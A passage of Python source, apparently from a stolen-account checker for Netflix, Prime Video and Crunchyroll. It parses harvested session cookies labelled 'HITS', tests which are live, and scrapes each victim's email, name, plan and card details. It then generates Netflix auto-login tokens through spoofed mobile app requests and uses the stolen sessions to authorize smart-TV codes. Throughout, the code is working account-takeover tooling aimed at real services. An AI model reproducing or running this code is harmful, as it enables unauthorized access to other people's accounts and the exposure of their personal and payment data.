    return hashlib.sha256("\n".join(sorted(parts)).encode("utf-8", errors="ignore")).hexdigest() if parts else ""


def normalize_plan(plan: str) -> str:
    p = (plan or "").lower()
    if "premium" in p or "mega" in p:
        return "premium"
    if "standard" in p or "fan" in p:
        return "standard"
    if "basic" in p:
        return "basic"
    if "mobile" in p:
        return "mobile"
    return "other"


def plan_label_cn(plan_key: str, plan_name: str = "") -> str:
    if plan_name:
        low = plan_name.lower()
        if "premium" in low or "mega" in low:
            return "高级"
        if "standard" in low or "fan" in low:
            return "标准"
        if "basic" in low:
            return "基础"
        if "mobile" in low:
            return "移动"
    return PLAN_LABEL.get((plan_key or "").lower(), "高级")


# ── nftoken ────────────────────────────────────────────────────────────────
_IOS_API = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
_IOS_PARAMS = {
    "appVersion": "15.48.1",
    "config": (
        '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false",'
        '"cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true",'
        '"billboardEnabled":"true","sharksEnabled":"true",'
        '"useCDSGalleryEnabled":"true","avifFormatEnabled":"false"}'
    ),
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}
_IOS_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "accept-language": "en-US;q=1",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.context.pixel-density": "2.0",
}


def _cookie_header_from_ids(netflix_id: str, secure_id: str | None = None, extra: dict | None = None) -> str:
    parts = [f"NetflixId={netflix_id}"]
    if secure_id:
        parts.append(f"SecureNetflixId={secure_id}")
    if extra and extra.get("nfvdid"):
        parts.append(f"nfvdid={extra['nfvdid']}")
    return "; ".join(parts)


def generate_nftoken(netflix_id_raw, timeout=20, secure_id: str | None = None, extra_cookies: dict | None = None) -> Optional[str]:
    if not netflix_id_raw:
        return None
    netflix_id = urllib.parse.unquote(str(netflix_id_raw))
    secure = urllib.parse.unquote(str(secure_id)) if secure_id else None
    if extra_cookies and not secure:
        secure = extra_cookies.get("SecureNetflixId")
        if secure:
            secure = urllib.parse.unquote(str(secure))

    cookie_hdr = _cookie_header_from_ids(netflix_id, secure, extra_cookies)

    try:
        headers = dict(_IOS_HEADERS)
        headers["Cookie"] = cookie_hdr
        r = requests.get(_IOS_API, params=_IOS_PARAMS, headers=headers, timeout=timeout, verify=False)
        if r.status_code == 200:
            data = r.json()
            token_data = ((((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {})
            tok = token_data.get("token")
            if tok:
                return strip_surrogates(str(tok))
    except Exception as e:
        log.debug("ios nftoken fail: %s", e)

    try:
        payload = {
            "operationName": "CreateAutoLoginToken",
            "variables": {"scope": "WEBVIEW_MOBILE_STREAMING"},
            "extensions": {
                "persistedQuery": {
                    "version": 102,
                    "id": "76e97129-f4b5-41a0-a73c-12e674896849",
                }
            },
        }
        r2 = requests.post(
            "https://android13.prod.ftl.netflix.com/graphql",
            json=payload,
            headers={
                "User-Agent": UA_ANDROID,
                "Accept": "application/json",
                "Content-Type": "application/json",
                "Cookie": cookie_hdr,
            },
            timeout=timeout,
            verify=False,
        )
        if r2.status_code == 200:
            d = r2.json()
            tok = (d.get("data") or {}).get("createAutoLoginToken")
            if tok:
                return strip_surrogates(str(tok))
    except Exception as e:
        log.debug("android nftoken fail: %s", e)

    return None


def build_nftoken_links(tok: str) -> dict:
    raw = strip_surrogates(str(tok)).strip()
    safe = urllib.parse.quote(raw, safe="+/=-_.*")
    web_pc = f"https://netflix.com/?nftoken={safe}"
    web_mobile = f"https://netflix.com/unsupported?nftoken={safe}"
    intent = (
        "intent://netflix.com/unsupported?nftoken=" + safe
        + "#Intent;scheme=https;package=com.netflix.mediaclient;"
        + "S.browser_fallback_url=" + urllib.parse.quote(web_mobile, safe="")
        + ";end"
    )
    return {
        "pc": web_pc,
        "mobile": intent,
        "mobile_web": web_mobile,
        "tv": f"https://netflix.com/tv2?nftoken={safe}",
        "home": web_pc,
        "raw_token": raw,
    }


def _has_member_marker(html: str) -> bool:
    if not html:
        return False
    for m in (
        '"membershipStatus":"CURRENT_MEMBER"',
        '"membershipStatus": "CURRENT_MEMBER"',
        'CURRENT_MEMBER',
        '"emailAddress"',
        '"countryOfSignup"',
    ):
        if m in html:
            return True
    return False


def _looks_blocked(html: str, status: int) -> bool:
    if status in (403, 429):
        return True
    low = (html or "")[:4000].lower()
    for m in ("captcha", "challenge", "access denied", "too many requests", "rate limit", "bot detection"):
        if m in low:
            return True
    return False


def check_one_cookie(cookies: list, label: str = "", need_token: bool = False) -> dict:
    result = {
        "status": "error", "plan": None, "plan_key": "other", "email": None, "country": None,
        "extra_members": False, "cookies": cookies, "label": label, "error": None,
        "name": None, "price": None, "login_pc": None, "login_mobile": None, "login_tv": None,
        "netflix_id": None, "token": None,
    }
    jar = cookies_to_dict(cookies)
    if not any(jar.get(k) for k in ("NetflixId", "SecureNetflixId")):
        result["status"] = "expired"
        result["error"] = "missing NetflixId"
        return result

    session = requests.Session()
    session.trust_env = False
    session.verify = False
    session.headers.update({
        "User-Agent": UA_WEB,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "identity",
        "DNT": "1",
        "Upgrade-Insecure-Requests": "1",
    })
    for k, v in jar.items():
        session.cookies.set(k, v, domain=".netflix.com", path="/")

    last_err = None
    for attempt in range(MAX_RETRIES):
        try:
            url = "https://www.netflix.com/account" if attempt == 0 else f"https://www.netflix.com/account?_={int(time.time())}"
            resp = session.get(url, timeout=REQUEST_TIMEOUT, allow_redirects=True)
            final_url = (resp.url or "").lower()
            status = resp.status_code
            html = resp.text or ""

            if _looks_blocked(html, status):
                last_err = f"blocked ({status})"
                time.sleep(0.6 + attempt * 0.5)
                continue

            if status in (401, 403):
                result["status"] = "expired"
                result["error"] = f"http {status}"
                return result

            if "login" in final_url or "/signin" in final_url:
                result["status"] = "expired"
                result["error"] = "login redirect"
                return result

            if not _has_member_marker(html):
                if "/browse" in final_url and status == 200:
                    last_err = "browse redirect — retry"
                    time.sleep(0.4 + attempt * 0.3)
                    continue
                result["status"] = "expired"
                result["error"] = "not CURRENT_MEMBER"
                return result

            email = _djs(_rx(r'"emailAddress"\s*:\s*"([^"]+)"', html)) or "Unknown"
            country = _rx(r'"countryOfSignup"\s*:\s*"([A-Z]{2,3})"', html, "XX")
            plan = _djs(_rx(
                r'"localizedPlanName"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"', html
            ))
            if not plan:
                for c in ("Premium", "Standard with ads", "Standard", "Basic", "Mobile"):
                    if c in html:
                        plan = c
                        break
            plan = plan or "Unknown"
            plan_key = normalize_plan(plan)
            price = _djs(_rx(r'"planPrice"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"', html))
            extra_raw = _rx(r'"extraMemberSlots"\s*:\s*\{\s*"fieldType"\s*:\s*"Numeric"\s*,\s*"value"\s*:\s*(\d+)', html, "0")
            extra = int(extra_raw) > 0 if extra_raw.isdigit() else False
            name = _djs(_rx(r'"userInfo"\s*:\s*\{\s*"name"\s*:\s*"([^"]+)"', html)) or _djs(_rx(r'"firstName"\s*:\s*"([^"]+)"', html))

            _pm = html[html.find('"paymentMethods"'):html.find('"paymentMethods"') + 3500] if '"paymentMethods"' in html else ""
            card_brand = _rx(r'"paymentOptionLogo"\s*:\s*"([^"]+)"', _pm) or _rx(
                r'"type"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"', _pm
            )
            pay_type = _rx(r'"paymentMethod"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"', _pm)
            card_last4 = _rx(r'"displayText"\s*:\s*"([^"]+)"', _pm) or _rx(
                r'"displayText"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"', _pm
            )
            nextbill = _djs(_rx(r'"nextBillingDate"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"', html))
            streams = _rx(r'"maxStreams"\s*:\s*\{\s*"fieldType"\s*:\s*"Numeric"\s*,\s*"value"\s*:\s*(\d+)', html)
            q_raw = _rx(r'"videoQuality"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"', html).upper()
            quality_map = {"UHD": "uhd 4k", "FHD": "fhd 1080p", "HD": "hd 720p", "SD": "sd 480p"}
            quality = quality_map.get(q_raw, q_raw.lower() if q_raw else None)

            nid = jar.get("NetflixId") or jar.get("SecureNetflixId")
            result.update({
                "status": "working", "plan": plan, "plan_key": plan_key, "email": email,
                "country": country, "extra_members": extra, "name": name, "price": price,
                "netflix_id": nid, "error": None,
                "card_brand": card_brand or None,
                "pay_type": pay_type or None,
                "card_last4": card_last4 or None,
                "next_billing": nextbill or None,
                "max_streams": streams or None,
                "video_quality": quality,
            })
            if need_token and nid:
                tok = generate_nftoken(nid)
                if tok:
                    links = build_nftoken_links(tok)
                    result["token"] = tok
                    result["login_pc"] = links["pc"]
                    result["login_mobile"] = links["mobile"]
                    result["login_mobile_web"] = links.get("mobile_web") or links["mobile"]
                    result["login_tv"] = links["tv"]
            return result
        except (RequestException, ConnectionError, RemoteDisconnected) as e:
            last_err = str(e)
            time.sleep(0.35 + attempt * 0.3)
        except Exception as e:
            result["error"] = strip_surrogates(str(e))
            return result
    result["status"] = "error"
    result["error"] = last_err or "max retries"
    return result


# ═══════════════════ NETFLIX TV LOGIN ═══════════════════
def _extract_tv_device(html: str, url: str = "") -> str:
    patterns = [
        r'"deviceName"\s*:\s*"([^"]+)"',
        r'"deviceName"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"',
        r'"deviceModel"\s*:\s*"([^"]+)"',
        r'deviceName["\']?\s*[:=]\s*["\']([^"\']+)',
        r'<title>([^<]+)</title>',
    ]
    for p in patterns:
        m = re.search(p, html or "")
        if m:
            val = strip_surrogates(m.group(1)).strip()
            if val and "netflix" not in val.lower():
                return val
    return "Smart TV"


def _extract_tv_plan(html: str, default_plan: str = "") -> str:
    m = re.search(r'"localizedPlanName"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"', html or "")
    if m:
        return strip_surrogates(m.group(1))
    low = (html or "").lower()
    if "premium" in low:
        return "Premium"
    if "standard" in low:
        return "Standard"
    if "basic" in low:
        return "Basic"
    if "mobile" in low:
        return "Mobile"
    return default_plan or "Premium"


def activate_tv_code(cookie_header_or_list, code: str) -> dict:
    code = re.sub(r"[^A-Za-z0-9]", "", code or "").upper()
    out = {
        "ok": False, "message": "", "code": code,
        "device": "Smart TV", "plan": "", "plan_key": "other",
    }
    if len(code) < 4 or len(code) > 12:
        out["message"] = "invalid code — send only the tv code like 5483-4792"
        return out

    if isinstance(cookie_header_or_list, list):
        jar = cookies_to_dict(cookie_header_or_list)
    else:
        cookie_hdr = str(cookie_header_or_list)
        jar = {}
        for part in cookie_hdr.split(";"):
            if "=" in part:
                k, _, v = part.partition("=")
                jar[k.strip()] = v.strip()

    if not jar.get("NetflixId") and not jar.get("SecureNetflixId"):
        out["message"] = "cookie missing NetflixId"
        return out

    sess = requests.Session()
    sess.verify = False
    sess.trust_env = False
    for k, v in jar.items():
        sess.cookies.set(k, v, domain=".netflix.com", path="/")

    headers = {
        "User-Agent": UA_WEB,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate, br",
        "Connection": "keep-alive",
        "Upgrade-Insecure-Requests": "1",
        "Origin": "https://www.netflix.com",
        "Referer": "https://www.netflix.com/tv2",
    }

    last_err = None
    for attempt in range(3):
        try:
            try:
                sess.get("https://www.netflix.com/", headers=headers, timeout=15, allow_redirects=True)
            except Exception:
                pass

            r = sess.get("https://www.netflix.com/tv2", headers=headers, timeout=25, allow_redirects=True)
            html = r.text or ""
            auth = None
            for pat in [
                r'name="authURL"\s+value="([^"]+)"',
                r'authURL"\s*value="([^"]+)"',
                r'"authURL"\s*:\s*"([^"]+)"',
                r"authURL['\"]?\s*[:=]\s*['\"]([^'\"]+)",
            ]:
                m = re.search(pat, html)
                if m:
                    auth = m.group(1)
                    break
            if not auth:
                r = sess.get("https://www.netflix.com/tv8", headers=headers, timeout=20, allow_redirects=True)
                html = r.text or ""
                for pat in [
                    r'name="authURL"\s+value="([^"]+)"',
                    r'authURL"\s*value="([^"]+)"',
                    r'"authURL"\s*:\s*"([^"]+)"',
                ]:
                    m = re.search(pat, html)
                    if m:
                        auth = m.group(1)
                        break
            if not auth:
                if "login" in (r.url or "").lower():
                    out["message"] = "cookie dead — redirected to login"
                    return out
                last_err = "could not extract authURL"
                time.sleep(0.8)
                continue

            payload = {
                "flow": "websiteSignUp",
                "authURL": auth,
                "flowMode": "login",
                "withFields": "code",
                "code": code,
                "isTvUrl2": "true",
                "action": "loginAction",
            }
            post_headers = dict(headers)
            post_headers["Content-Type"] = "application/x-www-form-urlencoded"
            post_headers["Referer"] = "https://www.netflix.com/tv2"
            r2 = sess.post("https://www.netflix.com/tv2", data=payload, headers=post_headers, timeout=30, allow_redirects=True)
            final = (r2.url or "").lower()
            body = r2.text or ""
            body_low = body.lower()

            device = _extract_tv_device(body, final)
            plan_name = _extract_tv_plan(body)

            out["device"] = device
            out["plan"] = plan_name
            out["plan_key"] = normalize_plan(plan_name)

            if any(x in final for x in ("/browse", "/tv/out/success", "/profiles", "success")):
                out["ok"] = True
                out["message"] = "tv login done"
                return out
            if "invalid" in body_low or "incorrect" in body_low:
                out["message"] = "code invalid or expired — get a fresh code"
                return out
            if "expired" in body_low and "code" in body_low:
                out["message"] = "code expired — get a new one on tv"
                return out
            if any(x in body_low for x in ("success", "activated", "signed in", "start watching", "you're in")):
                out["ok"] = True
                out["message"] = "tv login done"
                return out
            if r2.status_code in (200, 302) and "login" not in final:
                out["ok"] = True
                out["message"] = "code submitted"
                return out
            last_err = f"unexpected response ({r2.status_code})"
        except (RequestException, ConnectionError, RemoteDisconnected) as e:
            last_err = str(e)[:120]
            time.sleep(1.0 + attempt)
        except Exception as e:
            last_err = str(e)[:120]
            time.sleep(0.8)

    out["message"] = f"tv error: {last_err or 'failed'}"
    return out


# ═══════════════════ PRIME VIDEO BACKEND ═══════════════════
def load_prime_store() -> list:
    return _load(PRIME_STORE_FILE, [])


def save_prime_store(data):
    _save(PRIME_STORE_FILE, data)


def normalize_to_netscape(raw_input: str) -> str:
    if not raw_input:
        return ""
    s = raw_input.strip()
    if s.startswith("[") and s.endswith("]"):
        try:
            arr, lines = json.loads(s), ["# Netscape HTTP Cookie File"]
            for c in arr:
                if not isinstance(c, dict):
                    continue
                dom = c.get("domain", ".amazon.com")
                pfx = "#HttpOnly_" if c.get("httpOnly") and not str(dom).startswith("#HttpOnly_") else ""
                lines.append(
                    f"{pfx}{dom}\tTRUE\t{c.get('path','/')}\t"
                    f"{'TRUE' if c.get('secure') else 'FALSE'}\t"
                    f"{int(c.get('expirationDate', 0) or 0)}\t{c.get('name','')}\t{c.get('value','')}"
                )
            return "\n".join(lines)
        except Exception:
            pass
    if "=" in s and "\t" not in s:
        return "# Netscape HTTP Cookie File\n" + "\n".join(
            f".amazon.com\tTRUE\t/\tFALSE\t0\t{p.split('=',1)[0].strip()}\t{p.split('=',1)[1].strip()}"
            for p in s.split(";") if "=" in p
        )
    return s


def parse_netscape_cookies(raw_cookie_text: str) -> dict:
    ck = {}
    for line in (raw_cookie_text or "").splitlines():
        line = line.strip()
        if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")):
            continue
        p = line.split("\t")
        if len(p) >= 7 and p[5].strip():
            ck[p[5].strip()] = "\t".join(p[6:]).strip().strip('"')
    return ck


def build_amazon_cookie_header(cookies_dict: dict) -> str:
    pairs = []
    for k, v in cookies_dict.items():
        ak = re.sub(r"-main-av$", "-main", k)
        pairs.append(f"{ak}={v}")
        if ak != k:
            pairs.append(f"{k}={v}")
    return "; ".join(pairs)


def build_prime_cookie_header(cookies_dict: dict) -> str:
    return "; ".join(f"{k}={v}" for k, v in cookies_dict.items())


def _prime_keys_present(text: str) -> bool:
    keys = ("at-main", "at-main-av", "session-token", "ubid-main", "ubid-main-av",
            "x-main", "sess-at-main", "sst-main")
    return any(k in (text or "") for k in keys)


def extract_prime_accounts_from_text(text: str, source_name: str = "HITS") -> list:
    if not text or not text.strip():
        return []
    text = text.strip()
    out = []

    if text.startswith("[") or text.startswith("{"):
        try:
            data = json.loads(text)
            if isinstance(data, dict):
                data = [data]
            if isinstance(data, list) and data:
                if all(isinstance(c, dict) and ("name" in c or "Name" in c) for c in data[:3]):
                    lines = ["# Netscape HTTP Cookie File"]
                    for c in data:
                        if not isinstance(c, dict):
                            continue
                        name = c.get("name") or c.get("Name")
                        value = c.get("value") if "value" in c else c.get("Value")
                        if not name:
                            continue
                        dom = c.get("domain") or c.get("Domain") or ".amazon.com"
                        path = c.get("path") or c.get("Path") or "/"
                        secure = "TRUE" if c.get("secure") or c.get("Secure") else "FALSE"
                        exp = int(c.get("expirationDate") or c.get("expires") or 0)
                        lines.append(f"{dom}\tTRUE\t{path}\t{secure}\t{exp}\t{name}\t{value}")
                    blob = "\n".join(lines)
                    if _prime_keys_present(blob):
                        return [{"raw": blob, "label": f"{source_name} json"}]
                for i, item in enumerate(data):
                    if isinstance(item, str) and _prime_keys_present(item):
                        out.append({"raw": normalize_to_netscape(item), "label": f"{source_name} #{i+1}"})
                    elif isinstance(item, dict):
                        raw = item.get("raw") or item.get("cookie") or item.get("cookies") or ""
                        if isinstance(raw, list):
                            raw = json.dumps(raw)
                        if isinstance(raw, str) and _prime_keys_present(raw):
                            out.append({"raw": normalize_to_netscape(raw),
                                        "label": item.get("label") or f"{source_name} #{i+1}"})
                        elif any(k in item for k in ("at-main", "at-main-av", "session-token", "ubid-main")):
                            pairs = [f"{k}={v}" for k, v in item.items() if isinstance(v, (str, int, float))]
                            if pairs:
                                out.append({"raw": normalize_to_netscape("; ".join(pairs)),
                                            "label": f"{source_name} #{i+1}"})
                if out:
                    return out
        except Exception:
            pass

    for pat in [r"\r?\n\s*\$\s*(?:\r?\n|$)", r"\r?\n\s*[-=~*]{3,}\s*(?:\r?\n|$)"]:
        if re.search(pat, text):
            raws = [b.strip() for b in re.split(pat, text) if _prime_keys_present(b)]
            if raws:
                return [{"raw": normalize_to_netscape(b), "label": f"{source_name} #{i+1}"}
                        for i, b in enumerate(raws)]

    if text.lower().count("netscape") > 1 or text.count("# Netscape") > 1:
        parts = [p.strip() for p in re.split(r"(?=# Netscape HTTP Cookie File)", text, flags=re.I) if p.strip()]
        raws = [p for p in parts if _prime_keys_present(p)]
        if raws:
            return [{"raw": normalize_to_netscape(p), "label": f"{source_name} #{i+1}"}
                    for i, p in enumerate(raws)]

    lines, blocks, curr, seen = text.splitlines(), [], [], False
    for line in lines:
        if ("\tat-main-av\t" in line or "\tat-main\t" in line or "\tat-main " in line) and seen:
            blocks.append("\n".join(curr).strip())
            curr = [line]
        else:
            if "\tat-main" in line:
                seen = True
            curr.append(line)
    if curr:
        blocks.append("\n".join(curr).strip())
    valid = [b for b in blocks if _prime_keys_present(b)]
    if len(valid) > 1:
        return [{"raw": normalize_to_netscape(b), "label": f"{source_name} #{i+1}"}
                for i, b in enumerate(valid)]

    if "at-main=" in text or "session-token=" in text or "ubid-main=" in text:
        chunks = [c.strip() for c in re.split(r"\n\s*\n+", text) if _prime_keys_present(c)]
        if len(chunks) > 1:
            return [{"raw": normalize_to_netscape(c), "label": f"{source_name} #{i+1}"}
                    for i, c in enumerate(chunks)]
        return [{"raw": normalize_to_netscape(text), "label": f"{source_name} single"}]

    if _prime_keys_present(text):
        return [{"raw": normalize_to_netscape(text), "label": f"{source_name} single"}]
    return []


def validate_prime_session(cookies_dict: dict) -> dict:
    if not any(k in cookies_dict for k in ("at-main", "at-main-av", "session-token")):
        return {"valid": False, "expired": True, "error": "missing auth cookies"}
    try:
        r = requests.get(
            AMZ_CBL_URL,
            headers={**DEF_PV_HDRS, "Cookie": build_amazon_cookie_header(cookies_dict)},
            allow_redirects=False, timeout=12, verify=False,
        )
        if r.status_code == 200 and ("cbl-input-code-form" in r.text or "cbl-registration-field" in r.text):
            return {"valid": True, "expired": False}
        if r.status_code in (301, 302, 307) and "signin" in r.headers.get("Location", ""):
            return {"valid": False, "expired": True, "error": "session expired"}
        return {"valid": False, "expired": False, "error": f"http {r.status_code}"}
    except Exception as e:
        return {"valid": False, "expired": False, "error": str(e)[:120]}


def fetch_prime_subscription(cookies_dict: dict) -> dict:
    lc = cookies_dict.get("lc-main-av") or cookies_dict.get("lc-main") or "en_US"
    info = {
        "valid": False, "plan": "Prime Video",
        "country": lc.split("_")[-1].upper() if "_" in lc else "US",
        "account_name": None, "payment_method": None, "subscription_id": None,
        "profiles": None,
        "ubid": cookies_dict.get("ubid-main-av") or cookies_dict.get("ubid-main") or "Unknown",
        "is_subscribed": False,
    }
    try:
        r = requests.get(
            "https://www.primevideo.com/settings/your-account",
            headers={**DEF_PV_HDRS, "Cookie": build_prime_cookie_header(cookies_dict)},
            allow_redirects=False, timeout=12, verify=False,
        )
        if r.status_code in (301, 302, 303, 307, 308) and "/region/" in r.headers.get("Location", ""):
            loc = r.headers.get("Location", "")
            url = loc if loc.startswith("http") else f"https://www.primevideo.com{loc}"
            r = requests.get(url,
                             headers={**DEF_PV_HDRS, "Cookie": build_prime_cookie_header(cookies_dict)},
                             allow_redirects=False, timeout=12, verify=False)
        if r.status_code == 200:
            t = r.text
            info["valid"] = True
            c_m = re.search(r'"recordTerritory":\s*"([^"]+)"', t)
            plan_m = re.search(r'"header":\s*\{\s*"title":\s*\{[^}]*"string":\s*"([^"]+)"', t)
            sub_m = re.search(r'subscriptionId=([A-Z0-9]+)', t)
            if c_m:
                info["country"] = c_m.group(1).upper()
            if sub_m:
                info["subscription_id"] = sub_m.group(1)
            info["plan"] = plan_m.group(1) if plan_m else ("Amazon Prime" if "Amazon Prime" in t else "Prime Video")
            card_m = re.search(r'"paymentMethodNumber":\s*\{\s*"prefix":\s*"([^"]*)",\s*"lastDigits":\s*"([^"]*)"\s*\}', t)
            hdr_m = re.search(r'"paymentMethodHeader":\s*"([^"]+)"', t)
            if card_m:
                info["payment_method"] = f"{hdr_m.group(1) if hdr_m else 'Card'} •••• {card_m.group(2)}"
            info["is_subscribed"] = bool(info["subscription_id"] or info["payment_method"])
        else:
            info["valid"] = True
    except Exception:
        pass
    return info


def pair_prime_smart_tv(cookies_dict: dict, tv_code: str) -> dict:
    code = re.sub(r"[^A-Za-z0-9]", "", tv_code or "").upper().strip()
    if len(code) != 6:
        return {"success": False, "error": "invalid tv code — need 6 characters"}
    s = requests.Session()
    s.verify = False
    ck_hdr = build_amazon_cookie_header(cookies_dict)
    hdrs = {**DEF_PV_HDRS, "Cookie": ck_hdr}
    try:
        r = s.get(AMZ_CBL_URL, headers=hdrs, allow_redirects=False, timeout=12)
    except Exception as e:
        return {"success": False, "error": f"cbl unreachable: {e}"}
    if r.status_code in (301, 302) and "signin" in r.headers.get("Location", ""):
        return {"success": False, "error": "session expired"}
    if r.status_code != 200:
        return {"success": False, "error": f"cbl page http {r.status_code}"}
    csrf_m = re.search(r"name=['\"]csrfToken['\"][^>]*value=['\"]([^'\"]+)['\"]", r.text, re.I)
    if not csrf_m:
        return {"success": False, "error": "csrf token missing"}
    lang_m = re.search(r"name=['\"]language['\"][^>]*value=['\"]([^'\"]+)['\"]", r.text, re.I)
    for k, v in s.cookies.get_dict().items():
        ck_hdr += f"; {k}={v}"
    post_hdrs = {
        **hdrs, "Cookie": ck_hdr,
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": "https://www.amazon.com",
        "Referer": AMZ_CBL_URL,
    }
    try:
        pr = s.post(
            AMZ_CBL_URL,
            data={
                "csrfToken": csrf_m.group(1),
                "cbl-code": code,
                "language": lang_m.group(1) if lang_m else "en_US",
            },
            headers=post_hdrs, allow_redirects=False, timeout=15,
        )
    except Exception as e:
        return {"success": False, "error": f"submit failed: {e}"}
    loc = pr.headers.get("Location", "")
    st = parse_qs(urlparse(loc).query).get("cbl-status", [""])[0]
    if any(k in loc or k in st for k in ("success", "successfully_authorized")):
        return {"success": True, "device": "Smart TV"}
    if "/a/code/info" in loc:
        try:
            ir = s.get(loc if loc.startswith("http") else f"https://www.amazon.com{loc}",
                       headers=hdrs, timeout=12)
            dev_m = re.search(r'<div class="a-column a-span9 a-span-last">\s*([^<]+)\s*</div>', ir.text, re.I)
            app_csrf = (re.search(r'name=[\'"]csrfToken[\'"]\s+value=[\'"]([^\'"]+)[\'"]', ir.text, re.I) or csrf_m).group(1)
            ar = s.post(
                "https://www.amazon.com/a/code/info/approve",
                data={"cbl-code": code, "csrfToken": app_csrf},
                headers={**post_hdrs, "Referer": loc},
                allow_redirects=False, timeout=15,
            )
            aloc = ar.headers.get("Location", "")
            ast = parse_qs(urlparse(aloc).query).get("cbl-status", [""])[0]
            if any(k in aloc or k in ast for k in ("success", "successfully_authorized")) or ar.status_code == 200:
                return {"success": True, "device": dev_m.group(1).strip() if dev_m else "Smart TV"}
            return {"success": False, "error": f"authorization rejected ({ast or aloc})"}
        except Exception as e:
            return {"success": False, "error": f"approve step: {e}"}
    if "invalid_code" in st or "invalid_code" in loc:
        return {"success": False, "error": "tv code invalid or expired"}
    if "/ap/signin" in loc:
        return {"success": False, "error": "session expired"}
    if pr.status_code == 200 and any(k in pr.text for k in ("success", "Connected", "Connecté")):
        return {"success": True, "device": "Smart TV"}
    return {"success": False, "error": "tv authorization unsuccessful"}


def take_prime_from_store() -> Optional[dict]:
    store = load_prime_store()
    if not store:
        return None
    dead = []
    winner = None
    for i, entry in enumerate(store[:20]):
        raw = entry.get("raw") or ""
        ck = parse_netscape_cookies(raw)
        if not ck:
            dead.append(i)
            continue
        v = validate_prime_session(ck)
        if not v.get("valid"):
            dead.append(i)
            continue
        info = fetch_prime_subscription(ck)
        winner = {"entry": entry, "cookies": ck, "info": info}
        break
    if dead:
        new_store = [e for i, e in enumerate(store) if i not in dead]
        save_prime_store(new_store)
    return winner


# ═══════════════════ CRUNCHYROLL BACKEND ═══════════════════
def load_cr_store() -> list:
    return _load(CR_STORE_FILE, [])


def save_cr_store(data):
    _save(CR_STORE_FILE, data)


def parse_cr_cookies(raw_text: str) -> dict:
    text = (raw_text or "").strip()
    ck = {}
    if not text:
        return ck
    if text.startswith("["):
        try:
            arr = json.loads(text)
            for c in arr:
                if isinstance(c, dict) and c.get("name") and c.get("value") is not None:
                    ck[str(c["name"])] = str(c["value"])
            if ck:
                return ck
        except Exception:
            pass
    if "\t" in text:
        for line in text.splitlines():
            line = line.strip()
            if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")):
                continue
            p = line.split("\t")
            if len(p) >= 7 and p[5].strip():
                ck[p[5].strip()] = "\t".join(p[6:]).strip().strip('"')
        if ck:
            return ck
    for part in re.split(r"[;\n]", text):
        part = part.strip()
        if "=" in part:
            k, _, v = part.partition("=")
            k, v = k.strip(), v.strip().strip('"')
            if k and v and len(k) < 80:
                ck[k] = v
    return ck


def build_cr_cookie_header(cookies_dict: dict) -> str:
    return "; ".join(f"{k}={v}" for k, v in cookies_dict.items())


def _cr_keys_present(text: str) -> bool:
    keys = ("etp_rt", "c_secure_login", "c_secure_uid", "c_secure_pass", "session_id",
            "c_secure_uid_enc", "cr_session", "c_secure_rtk")
    return any(k in (text or "") for k in keys)


def extract_cr_accounts_from_text(text: str, source_name: str = "HITS") -> list:
    if not text or not text.strip():
        return []
    text = text.strip()
    out = []

    if text.startswith("[") and text.endswith("]"):
        try:
            arr = json.loads(text)
            if isinstance(arr, list) and arr and all(isinstance(c, dict) and "name" in c for c in arr[:3]):
